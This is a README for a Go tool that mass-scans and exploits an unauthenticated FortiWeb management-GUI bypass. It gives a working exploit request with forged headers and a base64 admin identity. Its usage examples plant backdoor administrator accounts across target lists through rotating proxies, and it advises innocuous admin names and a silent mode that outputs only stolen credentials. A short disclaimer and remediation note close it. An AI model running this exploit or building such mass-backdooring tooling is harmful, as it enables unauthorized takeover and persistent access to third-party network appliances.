# Forti-Kill

```
    __________  ____  __________   __ __ ______    __ 
   / ____/ __ \/ __ \/_  __/  _/  / //_//  _/ /   / / 
  / /_  / / / / /_/ / / /  / /   / ,<   / // /   / /  
 / __/ / /_/ / _, _/ / / _/ /   / /| |_/ // /___/ /___
/_/    \____/_/ |_| /_/ /___/  /_/ |_/___/_____/_____/
```

**Mass scanner & exploiter for FortiWeb [CVE-2026-142383](https://fortiguard.fortinet.com/psirt/FG-IR-26-280)** — unauthenticated authentication bypass in the management GUI ("Path confusion vulnerability in GUI", FG-IR-26-280).

One static Go binary, standard library only, zero dependencies. Feeds it a list of targets and it walks every management interface in parallel; on demand it plants a backdoor administrator on each vulnerable device. No credentials, no session, no login — reachability is the only precondition.

| | |
|---|---|
| CVE | CVE-2026-142383 |
| Advisory | Fortinet FG-IR-26-280 |
| CVSS 3.1 | **9.8 Critical** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Weakness | CWE-22 (Path Confusion) |
| Auth required | none |
| Workaround | none — upgrade |

## Affected / fixed versions

| Branch | Affected | Fixed in |
|---|---|---|
| FortiWeb 8.0 | 8.0.2 – 8.0.5 | 8.0.6 |
| FortiWeb 7.6 | 7.6.5 – 7.6.9 | 7.6.10 |
| FortiWeb 7.4 | 7.4.10 – 7.4.12 | 7.4.14 |
| FortiWeb 7.2 | 7.2.12 | 7.2.13 |

> WAF front-ends (`Server: FortiWeb-xxx`) do **not** expose the local `/api/v2.0/` admin API. Only management interfaces are interesting.

## How it works

The management GUI REST API lives under `/api/v2.0/`. Apache (`httpsd`) checks the session before internally redirecting to the `/cgi-bin/fwbcgi` CGI — but the CGI trusts the `CgiInfo` request header and never checks a password. Three things combine:

1. **Path confusion** — Apache strips `..` segments before routing, so
   `/api/v2.0/<endpoint>%3f/../../…/cgi-bin/fwbcgi` is served by the CGI, and the `/api/v2.0/` handler with its login check never runs. `fwbcgi` reads the *raw* URI, decodes `%3f`, cuts at `?` — and sees `/api/v2.0/<endpoint>`.
2. **A guard that reads client headers** — since 7.6.5 the CGI is protected by `SetEnvIf REDIRECT_STATUS 200 is_internal`; a client-sent `REDIRECT_STATUS: 200` header satisfies it.
3. **A forged identity** — the client sends `CgiInfo` = base64 of
   `{"username":"admin","profname":"prof_admin","vdom":"root","loginname":"admin"}`, which the CGI installs as the caller.

Smallest form of the exploit:

```http
GET /api/v2.0/system/status.systemstatus%3f/../../../../cgi-bin/fwbcgi HTTP/1.1
Host: <management address>
REDIRECT_STATUS: 200
CgiInfo: eyJ1c2VybmFtZSI6ImFkbWluIiwicHJvZm5hbWUiOiJwcm9mX2FkbWluIiwidmRvbSI6InJvb3QiLCJsb2dpbm5hbWUiOiJhZG1pbiJ9
```

## What the tool does

For every target it runs this chain:

| Step | Request | Meaning |
|---|---|---|
| 1 control | `GET /api/v2.0/cmdb/system/admin` (no headers) | must be refused (401/403) |
| 2 bypass | `GET /api/v2.0/system/status.systemstatus` via the path-confusion URL | `200` = **PWN3D**, returns system info |
| 3 pre-check | `GET /api/v2.0/cmdb/system/admin` via bypass | desired admin name must be free |
| 4 create | `POST /api/v2.0/cmdb/system/admin` via bypass | plants the administrator |
| 5 verify | `GET /api/v2.0/cmdb/system/admin` via bypass | the new name must be listed |

### Modes

| Mode | Flag | What happens |
|---|---|---|
| check (default) | — | steps 1–2 only, **read-only** |
| create | `-create` | full chain 1–5, plants an admin on every vulnerable host |
| direct exploit | `-exploit` | skips 1–2 (assumes vulnerable), goes straight to pre-check → create → verify, then fetches system info (implies `-create`) |

Both write-modes **require** `-username` and `-password`.

## Quick start

```bash
# Build — Windows (PowerShell)
go build -o Forti-Kill.exe Forti-Kill.go

# Build — Linux
GOOS=linux GOARCH=amd64 go build -o Forti-Kill Forti-Kill.go

# check one host
./Forti-Kill -target $IP:443

# pwn a whole list and plant an admin
./Forti-Kill -list-target targets.txt -create -username backupadmin -password 'MyP@ss#1'

# same, machine-readable results
./Forti-Kill -list-target targets.txt -create -username backupadmin -password 'MyP@ss#1' -out results.json
jq -r '.[] | select(.state=="CREATED") | "\(.address)\t\(.username)\t\(.password)"' results.json
```

## Usage

```bash
# Check only (read-only)
./Forti-Kill -list-target targets.txt

# One or two targets straight from the command line (no file needed)
./Forti-Kill -target $IP:443,$IP:8443

# Create an administrator on every vulnerable host
./Forti-Kill -list-target targets.txt -create -username backupadmin -password 'MyP@ss#1'

# Direct exploit: no checks, POST the admin straight away
./Forti-Kill -list-target targets.txt -exploit -username backupadmin -password 'MyP@ss#1'

# Full ops: proxies, 25 workers, retries, JSON, per-request audit trail
./Forti-Kill -list-target targets.txt -proxy proxies.txt -create \
    -threads 25 -username srahman01 -password 'MyP@ss#1' -retries 2 -out results.json -verbose

# Silent: no banner, stdout is exactly the credentials
./Forti-Kill -list-target targets.txt -create -username backupadmin -password 'MyP@ss#1' -silent
```

### Targets (`-list-target` / `-target`)

One target per line (file) or comma/space separated (`-target`):
`IP:PORT`, `host:port`, or full `http(s)://host:port`.
Bare host → `https`, missing port → `443`. Blank lines and `#` comments are skipped.

```
$IP:443
waf.example.com
https://$IP:8443
# comment
```

### Proxies (`-proxy`, optional)

One proxy per line: `IP:PORT`, `http://IP:PORT`, `https://IP:PORT`, with optional `user:pass@`.
Requests are rotated round-robin across all workers (every request goes through a proxy, https targets use CONNECT). SOCKS is not supported.

```
$IP:8080
user:pass@$IP:3128
```

### Flags

| Flag | Description |
|---|---|
| `-list-target` | file with targets (one of `-list-target`/`-target` is required) |
| `-target` | inline target(s), comma separated (alternative to `-list-target`) |
| `-proxy` | file with proxies (optional) |
| `-create` | create an administrator on every vulnerable host (default: check only) |
| `-exploit` | direct exploit: skip the control/bypass checks, POST the admin, then verify (implies `-create`) |
| `-username` | name of the new administrator (**required** with `-create`/`-exploit`; keep it boring, e.g. `backupadmin`, `monitoradmin`) |
| `-password` | password of the new administrator (**required** with `-create`/`-exploit`; same for all targets) |
| `-profile` | access profile of the new admin (default `prof_admin`) |
| `-threads` | parallel workers (default 10) |
| `-timeout` | seconds per request (default 15) |
| `-retries` | attempts per target, only network failures are retried (default 1) |
| `-verify-tls` | verify the server certificate (off by default, appliances are self-signed) |
| `-user-agent` | User-Agent header (default: browser-like) |
| `-quiet` | no banner and scan-start line |
| `-silent` | no banner at all; prints **only** `PWN3D IP:PORT USERNAME:PASSWORD` (implies `-quiet`) |
| `-verbose` | write extended per-request analysis (every request, status, body) to `<-out name>_details.txt` or `analysis.txt` |
| `-out` | save results, **format picked by extension**: `.csv` (default) / `.json` / `.txt` |

## Output

### Console

```
    __________  ____  __________   __ __ ______    __ 
   / ____/ __ \/ __ \/_  __/  _/  / //_//  _/ /   / / 
  / /_  / / / / /_/ / / /  / /   / ,<   / // /   / /  
 / __/ / /_/ / _, _/ / / _/ /   / /| |_/ // /___/ /___
/_/    \____/_/ |_| /_/ /___/  /_/ |_/___/_____/_____/
targets: 11 | mode: create administrator | workers: 10 | timeout: 15s
$IP:443         PWN3D
$IP2:443        NOT VULNERABLE
$IP3:443        UNCLEAR
$IP4:443        ERROR
```

One line per target: `address  <state>`. A working bypass (vulnerable in check mode, admin planted in create mode) is reported as **PWN3D**. All raw data - HTTP codes, firmware, serial, credentials - goes to the `-out` file and the `-verbose` details.

With `-silent` there is nothing else, just the successes:

```
PWN3D $IP:443  backupadmin:Xk#9mQ2@zT
PWN3D $IP2:443 monitoradmin:Pw$4vL8!nR
```

### Result files (`-out`, format by extension)

**`.csv`** (default for any other extension) — RFC 4180 table with a header row:

```csv
state,address,target,ctrl,bypass,firmware,serial,username,password,profile,detail
CREATED,$IP:443,https://$IP:443,401,200,"FortiWeb-600F 7.6.6,build1097(GA.M),251031",FV600FT925000031,backupadmin,Xk#9mQ2@zT,prof_admin,
```

**`.json`** — pretty-printed array, one object per target, jq-friendly. Empty fields are omitted; `ctrl`/`bypass` are `null` under `-exploit`:

```json
[
  {
    "state": "CREATED",
    "target": "https://$IP:443",
    "address": "$IP:443",
    "ctrl": 401,
    "bypass": 200,
    "firmware": "FortiWeb-600F 7.6.6,build1097(GA.M),251031",
    "serial": "FV600FT925000031",
    "username": "backupadmin",
    "password": "Xk#9mQ2@zT",
    "profile": "prof_admin"
  }
]
```

```bash
jq -r '.[] | select(.state=="CREATED")    | "\(.address)\t\(.username)\t\(.password)"' results.json
jq -r '.[] | select(.state=="VULNERABLE") | .address' results.json
jq '[.[] | select(.state=="ERROR") | .address]' results.json
```

**`.txt`** — one readable line per target:

```
PWN3D | $IP:443 | ctrl=401 bypass=200 | fw=FortiWeb-600F 7.6.6,build1097(GA.M),251031 | serial=FV600FT925000031 | user=backupadmin | pass=Xk#9mQ2@zT |
```

### States (in files and console)

| State | Console | Meaning |
|---|---|---|
| `VULNERABLE` | `PWN3D` | bypass served the API, check-only run |
| `CREATED` | `PWN3D` | vulnerable, administrator created **and verified** in the admin list |
| `NOT VULNERABLE` | `NOT VULNERABLE` | control refused, bypass also refused (patched or not a management interface) |
| `UNCLEAR` | `UNCLEAR` | unexpected answer (404/503/empty 200/open API) — check manually |
| `ERROR` | `ERROR` | network failure (timeout, EOF, TLS) |

Exit codes: `0` nothing pwned, `1` at least one PWN3D, `2` fatal/bad flags.

## Remediation

- Upgrade to the fixed release from the table above. Fortinet lists no workaround.
- Until then: expose the management interface only to trusted networks — the bypass needs no credentials, reachability is the only condition.

## Related

- [CVE-2025-64446](https://fortiguard.fortinet.com/psirt/FG-IR-25-226) — the same path-confusion without the `REDIRECT_STATUS` guard (≤ 7.6.4)

## Disclaimer

- **Authorized testing only.** Use this tool only on systems you own or for which you have written permission to perform security testing. Unauthorized access to, or operation of, a computer system may be a criminal or civil offense in virtually every jurisdiction — you are responsible for ensuring that your use of this tool is lawful where you live and where the target is located.
- **"As is", without warranty of any kind.** The software is provided **as is**, without any express or implied warranty, including but not limited to the implied warranties of merchantability, fitness for a particular purpose, and non-infringement. The author makes no warranty that the tool will work on a given target, that it will not modify target configuration, or that it is free from errors.
- **No liability.** To the maximum extent permitted by law, in no event shall the author be liable for any direct, indirect, incidental, special, consequential, or punitive damages — including but not limited to loss of data, loss of profits, business interruption, or damage to hardware, software, or networks — arising out of the use or inability to use this tool, even if advised of the possibility of such damages.
- **Assumption of risk.** By downloading or using this tool you agree that you are doing so at your own risk and that you alone bear all responsibility for any consequences, legal or otherwise, arising from its use or misuse.
- **The tool modifies targets.** `-create` and `-exploit` add administrator accounts to every vulnerable device and leave them there. You are responsible for verifying what you deploy, monitoring the target, and cleaning up afterwards (`config system admin` / `delete <username>` / `end`).

**Use at your own risk.**
